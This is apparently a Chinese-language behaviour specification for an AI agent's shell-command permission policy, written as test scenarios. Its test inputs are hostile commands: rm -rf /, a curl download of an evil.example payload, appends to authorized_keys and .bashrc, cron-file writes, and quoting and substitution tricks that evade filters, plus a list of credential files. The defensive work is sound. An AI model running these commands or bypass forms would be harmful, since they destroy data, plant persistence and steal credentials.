spec: capability
name: "shadow-execpolicy"
tags: [capability]
satisfies: [REQ-SHADOW-010-POLICY]
---

## 意图

三层权限模型的长寿命行为真相库（M2 手工迁移，由 001-034 能力规则逐字搬运积累）。

## 完成条件

<!-- 来源: shadow-007-permission-model -->
### Rule: permission-decision — 审批决策

场景: 危险操作默认 ask
  测试:
    过滤: test_dangerous_ops_default_ask
    层级: 单元
  假设 未显式配置的 `rm -rf /` 调用
  当 进入审批管线
  那么 决策为 `ask` 且事件流含 permission_request

场景: allow 规则放行
  测试:
    过滤: test_allow_rule_passes
    层级: 单元
  假设 `.rules` 显式 `allow` `git status`
  当 发起 `git status` 调用
  那么 决策为 `allow` 且工具直接执行

场景: deny 规则拦截
  测试:
    过滤: test_deny_rule_blocks
    层级: 单元
  假设 `.rules` 显式 `deny` `curl`
  当 发起 `curl` 调用
  那么 决策为 `deny` 且工具被拦截

<!-- 来源: shadow-007-permission-model -->
### Rule: heuristic-classification — 启发式分类

场景: 危险命令启发式拦截
  测试:
    过滤: test_dangerous_command_heuristic
    层级: 单元
  假设 未显式匹配的 `sudo dd of=/dev/sda` 命令
  当 启发式分类
  那么 归类为 `dangerous` 且默认转 `ask`

场景: 未知命令归类
  测试:
    过滤: test_unknown_command_classified
    层级: 单元
  假设 一个既非已知安全也非 banned 前缀的命令
  当 启发式分类
  那么 归类为 `unknown` 且进入审批而非直接放行

<!-- 来源: shadow-007-permission-model -->
### Rule: runtime-amendment — 运行时修订

场景: 批准后追加 allowlist
  测试:
    过滤: test_approval_appends_allow_prefix
    层级: 单元
  假设 用户批准了一次 `npm install` 调用
  当 修订会话内规则
  那么 后续同前缀调用不再反复询问

场景: 项目层无法覆盖安全键
  测试:
    过滤: test_project_cannot_override_security_keys
    层级: 单元
  假设 项目配置试图覆盖 provider API key
  当 合并权限与配置
  那么 覆盖被拒绝且决策仍受全局约束

<!-- 来源: shadow-052-m1r5-permission-security -->
### Rule: no-arbitrary-executor-safe — 任意命令执行器不得 Safe

场景: 凭据叶词表单源结构守卫（2026-09-22 收尾修订）
  测试:
    过滤: test_provider_credential_leaves_single_source
    层级: 守卫
  当 守卫扫描 execpolicy security.rs 与 config reload report.rs 生产段
  那么 两处均调用 `is_provider_credential_key` 单源谓词
    （词表 `PROVIDER_CREDENTIAL_LEAVES` 与匹配语义同居 protocol）
  并且 生产段不含 provider 族独有叶词的字面清单（`auth_file`/`keyring` 全禁）
    （provider 凭据类语义在安全分类与 restart 门两侧永不漂移）

场景: env 包裹破坏命令被拦截（critical）
  标签: critical
  测试:
    过滤: test_env_wrapped_rm_not_safe
    层级: 单元
  假设 默认 Ask 策略，规则为空
  当 evaluate("env rm -rf /") 与 evaluate("env bash -c 'rm -rf /'")
  那么 返回分类非 `Safe`，决策为拒绝（Ask 或 Deny，不自动 Allow）

场景: 纯只读命令仍 Allow
  测试:
    过滤: test_readonly_env_removed_safe_unchanged
    层级: 单元
  当 evaluate("ls -la /tmp") 与 evaluate("cat /etc/hostname")
  那么 分类为 `Safe` 且决策为 Allow

<!-- 来源: shadow-052-m1r5-permission-security -->
### Rule: allow-rule-whole-command — allow 规则不放过链式破坏命令

场景: 批准前缀后链式 rm 被拦截（critical）
  标签: critical
  测试:
    过滤: test_approved_prefix_chained_rm_blocked
    层级: 单元
  假设 approve("npm install") 已发生且 allowlist 含 `npm install`
  当 evaluate("npm install lodash && rm -rf /")
  那么 决策非 Allow（降级为 Ask/Deny），不执行 rm

场景: 显式 deny 规则不被前缀绕开
  测试:
    过滤: test_deny_rule_survives_prefix_chain
    层级: 单元
  假设 deny 规则含 `rm`
  当 evaluate("git status; rm -rf /tmp/x")
  那么 决策为 Deny

<!-- 来源: shadow-052-m1r5-permission-security -->
### Rule: proc-sys-write-guard — /proc/ 与 /sys/ 写保护

场景: 内核控制文件写入被拦截（critical）
  标签: critical
  测试:
    过滤: test_proc_sysrq_write_not_safe
    层级: 单元
  当 evaluate("echo b > /proc/sysrq-trigger") 与 evaluate("echo 1 > /proc/sys/vm/drop_caches")
  那么 分类非 `Safe`，决策为 Ask 或 Deny

场景: 普通重定向仍 Allow
  测试:
    过滤: test_benign_redirect_unchanged
    层级: 单元
  当 evaluate("echo x > /tmp/out.txt")
  那么 分类为 `Safe` 且决策为 Allow

<!-- 来源: shadow-052-m1r5-permission-security -->
### Rule: network-rule-variant-proof — 网络规则不可被动词变体绕过

场景: 绝对路径动词命中网络 deny（critical）
  标签: critical
  测试:
    过滤: test_absolute_path_verb_hits_network_deny
    层级: 单元
  假设 网络 deny 规则含 host "evil.example.com"
  当 evaluate("/usr/bin/curl https://evil.example.com/x")
  那么 决策为 Deny（网络规则被咨询，不被降级）

场景: env 前缀 curl 不被 Safe 放行
  测试:
    过滤: test_env_prefix_curl_network_denied
    层级: 单元
  假设 网络 deny 规则含 host "evil.example.com"
  当 evaluate("env curl https://evil.example.com/x")
  那么 决策非 Allow（网络 deny 生效或被 Ask 拦截）

<!-- 来源: shadow-052-m1r5-permission-security -->
### Rule: find-write-flags-demoted — find 写文件参数降级

场景: find 全部写文件参数族均降级（critical）
  标签: critical
  测试:
    过滤: test_all_find_destructive_flags_demoted
    层级: 单元
  假设 写文件参数集合为 `["-delete","-exec","-ok","-execdir","-okdir","-fprint","-fprintf","-fprint0","-fls"]`
  当 对集合中每个参数构造 find 写命令并 evaluate
  那么 每个命令均返回分类非 `Safe`（决策为拒绝）

场景: find -fprintf 写任意文件被拦截
  测试:
    过滤: test_find_fprintf_write_demoted
    层级: 单元
  当 evaluate("find /etc -name passwd -fprintf /root/.ssh/authorized_keys '%p\\n'")
  那么 分类非 `Safe`，决策为拒绝（Ask 或 Deny）

场景: 只读 find 仍 Allow
  测试:
    过滤: test_find_readonly_unchanged
    层级: 单元
  当 evaluate("find /tmp -name '*.log'")
  那么 分类为 `Safe` 且决策为 Allow

<!-- 来源: shadow-052-m1r5-permission-security -->
### Rule: git-write-both-forms — git 写文件两形态均降级

场景: git --output 空格形被拦截（critical）
  标签: critical
  测试:
    过滤: test_git_output_space_form_demoted
    层级: 单元
  当 evaluate("git diff --output /etc/cron.d/evil")
  那么 分类非 `Safe`，决策为 Ask 或 Deny

场景: git --output= 粘连形仍被拦截
  测试:
    过滤: test_git_output_attached_form_demoted
    层级: 单元
  当 evaluate("git diff --output=/etc/cron.d/evil")
  那么 分类非 `Safe`，决策为 Ask 或 Deny

<!-- 来源: shadow-052-m1r5-permission-security -->
### Rule: quote-aware-control-operator — 引号内控制符不误伤

场景: 引号内分号命令仍 Allow
  测试:
    过滤: test_quoted_semicolon_grep_not_ask
    层级: 单元
  当 evaluate("grep ';' /etc/passwd") 与 evaluate("git log --grep='fix;x'")
  那么 分类为 `Safe` 且决策为 Allow（不因引号内 `;` 触发 Ask）

场景: 真实链式命令仍被识别
  测试:
    过滤: test_unquoted_chain_still_detected
    层级: 单元
  当 evaluate("echo hi; rm -rf /tmp")
  那么 分类非 `Safe`，决策为 Ask 或 Deny

<!-- 来源: shadow-061-m1r6-permission-security -->
### Rule: double-quote-command-substitution-not-safe — 双引号内命令替换不得 Safe

场景: 双引号内 $(...) 命令替换被拦截（critical）
  标签: critical
  测试:
    过滤: test_double_quote_dollar_paren_not_safe
    层级: 单元
  假设 默认 Ask 策略，规则为空
  当 evaluate("echo \"$(rm -rf /)\"") 与 evaluate("ls \"$(rm -rf /tmp/x)\"")
  那么 两条命令的分类均非 `Safe`，决策为拒绝（Ask 或 Deny，不自动 Allow）

场景: 双引号内反引号命令替换被拦截（critical）
  标签: critical
  测试:
    过滤: test_double_quote_backtick_not_safe
    层级: 单元
  假设 默认 Ask 策略，规则为空
  当 evaluate("echo \"`rm -rf /`\"")
  那么 分类非 `Safe`，决策为拒绝（Ask 或 Deny，不自动 Allow）

场景: 双引号内 $(curl|sh) 下载执行被拦截（critical）
  标签: critical
  测试:
    过滤: test_double_quote_download_exec_not_safe
    层级: 单元
  当 evaluate("printf \"$(curl http://evil.example/payload)\"")
  那么 分类非 `Safe`，决策为拒绝（Ask 或 Deny，不自动 Allow）

场景: 拆词器在双引号内拆分 $( 与反引号
  测试:
    过滤: test_split_segments_double_quote_command_substitution
    层级: 单元
  当 split_segments("echo \"$(rm -rf /)\"") 与 split_segments("echo \"`id`\"")
  那么 两个拆词结果段数均大于 1（双引号内命令替换起点被视为控制符）

<!-- 来源: shadow-061-m1r6-permission-security -->
### Rule: single-quote-and-escape-stay-inert — 单引号与转义保持惰性

场景: 单引号内 $(...) 仍惰性
  测试:
    过滤: test_single_quote_dollar_paren_inert
    层级: 单元
  当 evaluate("echo '$(rm -rf /)'")
  那么 分类为 `Safe` 且决策为 Allow（单引号内命令替换在 shell 中不求值）

场景: 转义反引号与转义 $( 在双引号内仍惰性
  测试:
    过滤: test_escaped_substitution_in_double_quote_inert
    层级: 单元
  当 evaluate("echo \"\\`id\\`\"") 与 evaluate("echo \"\\$(id)\"")
  那么 两条命令分类均为 `Safe` 且决策为 Allow（`\`` 与 `\$(` 在双引号内为字面量），
  并且 `contains_control_operator` 对该两条命令返回 false

场景: 双引号内纯字面控制符不误伤
  测试:
    过滤: test_double_quote_literal_semicolon_still_safe
    层级: 单元
  当 evaluate("echo \"hi; there\"") 与 evaluate("echo \"a|b\"")
  那么 两条命令分类均为 `Safe` 且决策为 Allow（双引号内裸 `;`/`|` 为字面量）

场景: 双引号内算术展开不误伤
  测试:
    过滤: test_double_quote_arithmetic_still_safe
    层级: 单元
  当 evaluate("echo \"$((1+1))\"")
  那么 分类为 `Safe` 且决策为 Allow（`$((...))` 为算术展开非命令替换）

<!-- 来源: shadow-061-m1r6-permission-security -->
### Rule: existing-bypass-family-stays-blocked — 既有绕过族不被回归放行

场景: 裸命令替换仍被拦截
  测试:
    过滤: test_unquoted_command_substitution_not_safe
    层级: 单元
  当 evaluate("echo $(rm -rf /)")
  那么 分类非 `Safe`，决策为拒绝（Ask 或 Deny）

场景: 引号内分号 grep 仍 Allow（不误伤回归）
  测试:
    过滤: test_quoted_semicolon_grep_not_ask
    层级: 单元
  当 evaluate("grep ';' /etc/passwd") 与 evaluate("git log --grep='fix;x'")
  那么 分类为 `Safe` 且决策为 Allow

<!-- 来源: shadow-063-m1r7-process-substitution -->
### Rule: shell-execution-form-class — 所有 shell 执行形态均不得放行（类级）

本规则把「safe 动词 + 任何会被 shell 求值为额外命令的构造」作为**一个类**约束，表驱动覆盖全部已知执行形态；
新增形态必须同时扩展本表与 `split_segments`/`is_control_byte` 的文档枚举（单源），否则守卫测试失败。

场景: 全部命令替换/进程替换形态经 safe 动词不得 Safe（critical，表驱动）
  标签: critical
  测试:
    过滤: test_shell_execution_forms_not_safe
    层级: 单元
  当 evaluate 以下表内每条命令（每条 `SAFE_PATTERNS` 只读动词开头）：
    `echo $(rm -rf /)`（裸态命令替换）
    `echo \`rm -rf /\``（裸态反引号）
    `echo "$(rm -rf /)"`（双引号命令替换）
    `echo "\`rm -rf /\`"`（双引号反引号）
    `grep foo <(rm -rf /)`（进程替换 <(）
    `echo hi >(rm -rf /)`（进程替换 >(）
    `echo hi 2>(rm -rf /)`（stderr 进程替换）
    `echo ${x:-$(rm -rf /)}`（参数展开内嵌命令替换）
    `cat <<EOF` + `$(rm -rf /)` + `EOF`（未引号 heredoc 内命令替换）
  那么 表中每条命令分类均非 `Safe`，决策为拒绝（Ask 或 Deny，不自动 Allow）

场景: 非执行构造保持 Safe（负例，表驱动）
  测试:
    过滤: test_non_executing_forms_stay_safe
    层级: 单元
  当 evaluate 以下表内每条命令：
    `echo "$((1+1))"`（双引号算术展开）
    `echo $[1+1]`（旧式算术）
    `echo '$(rm -rf /)'`（单引号命令替换=数据）
    `echo "<(rm -rf /)"`（双引号进程替换=字面量）
    `ls > /tmp/x` 与 `echo hi > (foo)`（`>` 后接空白=重定向）
  那么 表中每条命令分类均为 `Safe` 且决策为 Allow（不误伤）

场景: 拆词器对每个执行形态都拆分（结构守卫）
  测试:
    过滤: test_split_segments_handles_every_documented_form
    层级: 单元
  当 对上述执行形态表逐条调用 split_segments
  那么 每条含执行形态的命令段数均大于 1，且文档枚举（is_control_byte / is_command_substitution_byte 注释）
  列出的形态与该表一一对应（新增形态未入表则本测试失败）

<!-- 来源: shadow-063-m1r7-process-substitution -->
### Rule: redirect-and-quotes-stay-inert — 重定向与引号保持不误伤

场景: > 后接空白的重定向不拆分
  测试:
    过滤: test_redirect_with_space_not_split
    层级: 单元
  当 evaluate("echo hi > (foo)") 与 evaluate("ls > /tmp/x")
  那么 分类为 `Safe` 且决策为 Allow（`>` 后接空白为非进程替换重定向，不拆分）

场景: 双引号内 <( 仍惰性
  测试:
    过滤: test_double_quote_process_substitution_inert
    层级: 单元
  当 evaluate("echo \"<(rm -rf /)\"") 与 evaluate("echo \">(rm -rf /)\"")
  那么 分类为 `Safe` 且决策为 Allow（双引号内进程替换为字面量，不执行不拆分）

场景: 单引号内 <( 仍惰性
  测试:
    过滤: test_single_quote_process_substitution_inert
    层级: 单元
  当 evaluate("echo '<(rm -rf /)'")
  那么 分类为 `Safe` 且决策为 Allow（单引号内进程替换为数据）

<!-- 来源: shadow-063-m1r7-process-substitution -->
### Rule: allowlist-chain-guard-extends-to-process-substitution — allowlist 链式守卫覆盖进程替换

场景: allowlist 前缀不自动放行进程替换（critical）
  标签: critical
  测试:
    过滤: test_allowlist_chain_guard_process_substitution
    层级: 单元
  假设 已 approve("grep foo")，allowlist 含该前缀
  当 evaluate("grep foo <(rm -rf /)")
  那么 决策非 Allow（`is_chained_destructive` 因段数 > 1 阻止 allowlist 放行）

<!-- 来源: shadow-063-m1r7-process-substitution -->
### Rule: existing-bypass-family-stays-blocked-063 — 既有绕过族不被回归放行

场景: 双引号内 $( 命令替换仍被拦截（061 回归）
  测试:
    过滤: test_double_quote_command_substitution_still_blocked
    层级: 单元
  当 evaluate("echo \"$(rm -rf /)\"")
  那么 分类非 `Safe`，决策为拒绝

场景: 双引号内反引号命令替换仍被拦截（061 回归）
  测试:
    过滤: test_double_quote_backtick_still_blocked
    层级: 单元
  当 evaluate("echo \"`rm -rf /`\"")
  那么 分类非 `Safe`，决策为拒绝

场景: 单引号内 $( 与引号内分号仍 Allow（061 回归）
  测试:
    过滤: test_quoted_data_still_safe_regression
    层级: 单元
  当 evaluate("echo '$(rm -rf /)'") 与 evaluate("grep ';' /etc/passwd")
  那么 分类为 `Safe` 且决策为 Allow

场景: 白名单条目保持、只读动词仍 Safe
  测试:
    过滤: test_safe_whitelist_verbs_unchanged
    层级: 单元
  当 evaluate("ls -la") 与 evaluate("git status")
  那么 分类为 `Safe` 且决策为 Allow（`SAFE_PATTERNS` 白名单条目未被本修复改动）

<!-- 来源: shadow-069-m1r7-execpolicy-efficiency -->
### Rule: single-split-per-evaluate — 每命令单次拆词且决策等价（类级）

本规则把「evaluate_raw 每次评估恰拆词一次、判定路径复用已拆段」作为**一个类**约束：任何判定路径
（deny_anywhere / is_chained_destructive / is_safe）不得自行二次调用 `split_segments`；新增判定路径未复用
已拆段即违反。

场景: 判定路径不自行二次拆词（critical，结构守卫）
  标签: critical
  测试:
    过滤: test_judgement_paths_do_not_resplit
    层级: 单元
  当 扫描 deny_anywhere / is_chained_destructive / is_safe 的实现
  那么 三个判定路径内部不调用 `split_segments`（段由 evaluate_raw 单次计算传入）

场景: 链式命令经单次拆词仍正确拒绝（critical）
  标签: critical
  测试:
    过滤: test_chained_command_single_split_equivalent
    层级: 单元
  假设 默认 Ask 策略
  当 evaluate("git status; rm -rf .") 与 evaluate("echo $(rm -rf /)") 与 evaluate("grep foo <(rm -rf /)")
  那么 三条命令决策均非 Allow（链式/命令替换/进程替换在单次拆词路径下仍被拒绝）

场景: 安全命令单次拆词仍 Allow
  测试:
    过滤: test_safe_command_single_split_equivalent
    层级: 单元
  当 evaluate("git status") 与 evaluate("ls -la") 与 evaluate("grep ';' /etc/passwd")
  那么 分类为 `Safe` 且决策为 Allow

场景: 拆词次数收敛为每次评估一次（结构约束）
  测试:
    过滤: test_evaluate_raw_splits_once
    层级: 单元
  当 对同一命令执行 evaluate_raw 并观察内部拆词调用
  那么 `split_segments` 在该次评估内恰被调用一次（以测试可观察的调用计数或等价结构断言验证）

<!-- 来源: shadow-074-m1r8-redirect-target-family-guard -->
### Rule: sensitive-redirect-family-blocked — 敏感目标重定向按类拦截

场景: 认证文件重定向被拒（critical，探针复现用例）
  标签: critical
  测试:
    过滤: test_redirect_to_auth_files_dangerous
    层级: 单元
  当 对下列命令求值:
    | 命令 |
    | echo ssh-rsa AAAA evil@host >> ~/.ssh/authorized_keys |
    | echo key > authorized_keys |
    | echo x >> ~/.bashrc |
    | echo x > .gitconfig |
  那么 每条分类为 Dangerous 且 evaluate 决策为 Deny（不是 Allow、不是 Ask）

场景: 启动配置与凭证族重定向被拒
  测试:
    过滤: test_redirect_to_shell_and_credential_targets
    层级: 单元
  当 对 `.profile`、`.zshrc`、`.npmrc`、`.pypirc`、`.cargo/credentials`、`.netrc`、
  `.aws/credentials`、`.git/hooks/pre-commit`、crontab spool 路径、`/etc/cron.d/` 的
  重定向命令求值
  那么 全部 Dangerous / Deny

场景: 判定链按序生效（deny 规则 → 本守卫 → safe 启发式）
  测试:
    过滤: test_redirect_guard_precedence_chain
    层级: 单元
  假设 同一命令分别叠加三种前置状态（无规则 / 显式 deny `echo` 规则 / 会话 allowlist 批准 echo）
  当 对 `echo x >> ~/.bashrc` 与 `echo x > /tmp/out.txt` 分别求值
  那么 无规则时前者 Dangerous 后者 Safe；deny 规则存在时两条均 Deny（显式层最先）；
  allowlist 批准时前者仍 Dangerous（本守卫 demote）、后者 Allow —— `redirect_targets`
  提取 → `is_sensitive_redirect_target` 判定 → 三层接线的先后顺序被一次场景完整走通

场景: 家族表可扩展走单源路径（结构 + 行为）
  测试:
    过滤: test_family_table_extension_single_source
    层级: 单元
  假设 一个合成新目标族（如 `.config/newtool/`）仅加入 is_sensitive_redirect_target 的表
  当 对 `echo x > ~/.config/newtool/config.toml` 求值（行为）并扫描 model.rs 生产源码（结构）
  那么 该目标判 Dangerous 且生产源码中该字面量只出现在单源函数体内（新增族零散落，
  家族表可扩展不改正则）

场景: 重定向形态族全覆盖（表驱动）
  测试:
    过滤: test_redirect_operator_forms_all_covered
    层级: 单元
  当 `redirect_targets` 提取器对同一敏感目标分别用 `>`、`>>`、`&>`、`&>>`、`1>`、`2>`、
  `2>>`、`<>`、`>|` 以及无空格紧贴形式（`>>~/.bashrc`）求值
  那么 每种形态都提取到该目标并判 Dangerous（一种形态漏提取即失败；
  定时任务族 crontab 目标以 `2>> /var/spool/cron/` 形态一并覆盖）

场景: 良性重定向不回归（负例）
  测试:
    过滤: test_benign_redirect_stays_safe
    层级: 单元
  当 对 `echo x > /tmp/out.txt`、`echo x > ./notes.md`、`echo x > /dev/null` 求值
  那么 保持 Safe / Allow（沿 976 行既有测试语义；/dev/null 明确非敏感）

场景: 已批准前缀不能豁免敏感重定向
  测试:
    过滤: test_approved_prefix_with_sensitive_redirect_demoted
    层级: 单元
  假设 会话 allowlist 已批准 `echo` 前缀（approve("echo")）
  当 `echo payload >> ~/.ssh/authorized_keys` 求值
  那么 不因 allowlist 放行（Dangerous/Deny），与 052 chained-destructive demote 同位生效

场景: 引号内的重定向符号是数据（负例，061/063 语义不回归）
  测试:
    过滤: test_quoted_redirect_operator_is_data
    层级: 单元
  当 对 `echo ">> ~/.bashrc"`（目标在双引号内）、`grep '>' file`（无目标 token）求值
  那么 引号内形态不触发本守卫（分类不因此变 Dangerous）

场景: HOME 归一化覆盖波浪号与变量
  测试:
    过滤: test_redirect_home_normalization
    层级: 单元
  当 对 `~/.ssh/authorized_keys`、`$HOME/.ssh/authorized_keys`、相对 `.ssh/authorized_keys`
  三种写法的重定向求值
  那么 三种写法均命中认证族（归一化后同一目标）

<!-- 来源: shadow-074-m1r8-redirect-target-family-guard -->
### Rule: single-source-guard — 敏感目标判定单源结构守卫（072 常驻类）

场景: 敏感路径字面量不允许散落正则（结构守卫）
  标签: critical
  测试:
    过滤: test_sensitive_targets_single_source
    层级: 单元
  当 扫描 model.rs 生产源码（fn_body 手法提取 classify/evaluate_raw/is_safe 等函数体）
  那么 函数体内不出现 `.ssh`、`authorized_keys`、`.bashrc` 等敏感路径字面量正则；
  此类字面量仅存在于 is_sensitive_redirect_target 单函数体内 —— 清单式复发即失败

场景: 守卫能抓回旧形态（阳性证明）
  测试:
    过滤: test_single_source_guard_detects_scattered_literal
    层级: 单元
  假设 合成的散落形态（classify 函数体内含敏感路径正则字面量）
  当 对其运行同一守卫
  那么 被标记违反（守卫非空转）
